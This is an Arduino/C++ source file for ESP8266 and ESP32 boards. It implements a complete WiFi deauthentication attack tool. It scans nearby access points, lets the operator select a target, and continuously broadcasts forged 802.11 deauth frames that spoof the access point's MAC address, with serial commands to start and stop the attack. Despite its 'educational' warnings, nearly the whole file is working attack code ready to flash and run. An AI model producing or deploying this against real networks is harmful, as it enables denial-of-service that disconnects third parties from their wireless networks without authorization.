/**
 * WiFi Deauthenticator (Educational)
 * Demonstrates 802.11 deauthentication attacks
 * FOR EDUCATIONAL PURPOSES ONLY - Use on your own networks
 * 
 * ⚠️ WARNING: Using this on networks you don't own is ILLEGAL
 */

#include <Arduino.h>

#ifdef ESP8266
  extern "C" {
    #include "user_interface.h"
  }
  #include <ESP8266WiFi.h>
#elif defined(ESP32)
  #include <WiFi.h>
  #include "esp_wifi.h"
#endif

// ============ CONFIGURATION ============
#define SCAN_INTERVAL 5000  // 5 seconds
#define MAX_APS 20
#define MAX_CLIENTS 50

// Deauth frame template
uint8_t deauthPacket[26] = {
  /*  0 - 1  */ 0xC0, 0x00,                         // Frame Control (deauth)
  /*  2 - 3  */ 0x00, 0x00,                         // Duration
  /*  4 - 9  */ 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, // Destination (broadcast)
  /* 10 - 15 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // Source (AP MAC)
  /* 16 - 21 */ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID (AP MAC)
  /* 22 - 23 */ 0x00, 0x00,                         // Sequence number
  /* 24 - 25 */ 0x01, 0x00                          // Reason code (1 = unspecified)
};

// ============ STRUCTURES ============
struct AccessPoint {
  uint8_t bssid[6];
  char ssid[33];
  int32_t rssi;
  uint8_t channel;
  bool selected;
};

AccessPoint accessPoints[MAX_APS];
int apCount = 0;
int selectedAP = -1;
bool attackRunning = false;

// ============ HELPER FUNCTIONS ============
void printMAC(uint8_t* mac) {
  for (int i = 0; i < 6; i++) {
    if (mac[i] < 0x10) Serial.print("0");
    Serial.print(mac[i], HEX);
    if (i < 5) Serial.print(":");
  }
}

String macToString(uint8_t* mac) {
  String result = "";
  for (int i = 0; i < 6; i++) {
    if (mac[i] < 0x10) result += "0";
    result += String(mac[i], HEX);
    if (i < 5) result += ":";
  }
  result.toUpperCase();
  return result;
}

// ============ SCANNING ============
void scanNetworks() {
  Serial.println("\n📡 Scanning for networks...");
  
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  
  int n = WiFi.scanNetworks(false, true);  // Include hidden networks
  
  apCount = min(n, MAX_APS);
  
  Serial.printf("\n📋 Found %d networks:\n", apCount);
  Serial.println("────────────────────────────────────────────────────────");
  Serial.println(" #  RSSI  Ch  BSSID              SSID");
  Serial.println("────────────────────────────────────────────────────────");
  
  for (int i = 0; i < apCount; i++) {
    memcpy(accessPoints[i].bssid, WiFi.BSSID(i), 6);
    strncpy(accessPoints[i].ssid, WiFi.SSID(i).c_str(), 32);
    accessPoints[i].ssid[32] = '\0';
    accessPoints[i].rssi = WiFi.RSSI(i);
    accessPoints[i].channel = WiFi.channel(i);
    accessPoints[i].selected = false;
    
    Serial.printf("%2d  %4d  %2d  ", i, accessPoints[i].rssi, accessPoints[i].channel);
    printMAC(accessPoints[i].bssid);
    Serial.printf("  %s\n", strlen(accessPoints[i].ssid) > 0 ? accessPoints[i].ssid : "<hidden>");
  }
  
  Serial.println("────────────────────────────────────────────────────────");
  WiFi.scanDelete();
}

// ============ DEAUTH ATTACK ============
void sendDeauth(uint8_t* apMac, uint8_t channel, int count) {
  // Set channel
  #ifdef ESP8266
    wifi_set_channel(channel);
  #elif defined(ESP32)
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  #endif
  
  // Build deauth packet
  memcpy(&deauthPacket[10], apMac, 6);  // Source
  memcpy(&deauthPacket[16], apMac, 6);  // BSSID
  
  // Send packets
  for (int i = 0; i < count; i++) {
    // Increment sequence number
    deauthPacket[22] = (i & 0x0F) << 4;
    deauthPacket[23] = (i >> 4) & 0xFF;
    
    #ifdef ESP8266
      wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0);
    #elif defined(ESP32)
      esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, sizeof(deauthPacket), false);
    #endif
    
    delay(1);
  }
}

void runAttack() {
  if (selectedAP < 0 || selectedAP >= apCount) {
    Serial.println("❌ No target selected!");
    return;
  }
  
  AccessPoint& ap = accessPoints[selectedAP];
  
  Serial.println("\n⚡ ATTACK RUNNING");
  Serial.printf("   Target: %s\n", ap.ssid);
  Serial.print("   BSSID:  ");
  printMAC(ap.bssid);
  Serial.printf("\n   Channel: %d\n", ap.channel);
  Serial.println("\n   Press 's' to stop\n");
  
  attackRunning = true;
  
  #ifdef ESP8266
    wifi_set_opmode(STATION_MODE);
    wifi_promiscuous_enable(0);
  #elif defined(ESP32)
    WiFi.mode(WIFI_STA);
    esp_wifi_set_promiscuous(false);
  #endif
  
  while (attackRunning) {
    sendDeauth(ap.bssid, ap.channel, 10);
    
    Serial.print(".");
    
    // Check for stop command
    if (Serial.available()) {
      char c = Serial.read();
      if (c == 's' || c == 'S') {
        attackRunning = false;
      }
    }
    
    delay(100);
  }
  
  Serial.println("\n\n🛑 Attack stopped\n");
}

// ============ MENU ============
void showMenu() {
  Serial.println("\n📋 Commands:");
  Serial.println("   scan     - Scan for networks");
  Serial.println("   select N - Select target (N = network number)");
  Serial.println("   attack   - Start deauth attack");
  Serial.println("   stop     - Stop attack");
  Serial.println("   info     - Show selected target");
  Serial.println("   help     - Show this menu\n");
}

void handleCommand(String cmd) {
  cmd.trim();
  cmd.toLowerCase();
  
  if (cmd == "scan") {
    scanNetworks();
  }
  else if (cmd.startsWith("select ")) {
    int num = cmd.substring(7).toInt();
    if (num >= 0 && num < apCount) {
      selectedAP = num;
      Serial.printf("\n✅ Selected: %s (%s)\n", 
                    accessPoints[num].ssid, 
                    macToString(accessPoints[num].bssid).c_str());
    } else {
      Serial.println("❌ Invalid selection");
    }
  }
  else if (cmd == "attack") {
    runAttack();
  }
  else if (cmd == "stop") {
    attackRunning = false;
  }
  else if (cmd == "info") {
    if (selectedAP >= 0) {
      AccessPoint& ap = accessPoints[selectedAP];
      Serial.println("\n📍 Selected Target:");
      Serial.printf("   SSID:    %s\n", ap.ssid);
      Serial.printf("   BSSID:   %s\n", macToString(ap.bssid).c_str());
      Serial.printf("   Channel: %d\n", ap.channel);
      Serial.printf("   RSSI:    %d dBm\n", ap.rssi);
    } else {
      Serial.println("⚠️ No target selected");
    }
  }
  else if (cmd == "help") {
    showMenu();
  }
}

// ============ SETUP ============
void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Serial.println("\n⚠️ WiFi Deauthenticator (Educational)");
  Serial.println("=====================================");
  Serial.println("\n🚨 WARNING: Use only on networks you own!");
  Serial.println("   Unauthorized use is ILLEGAL\n");
  
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  
  #ifdef ESP8266
    wifi_set_opmode(STATION_MODE);
  #endif
  
  showMenu();
  
  // Initial scan
  scanNetworks();
}

// ============ LOOP ============
void loop() {
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    handleCommand(cmd);
  }
  
  delay(10);
}
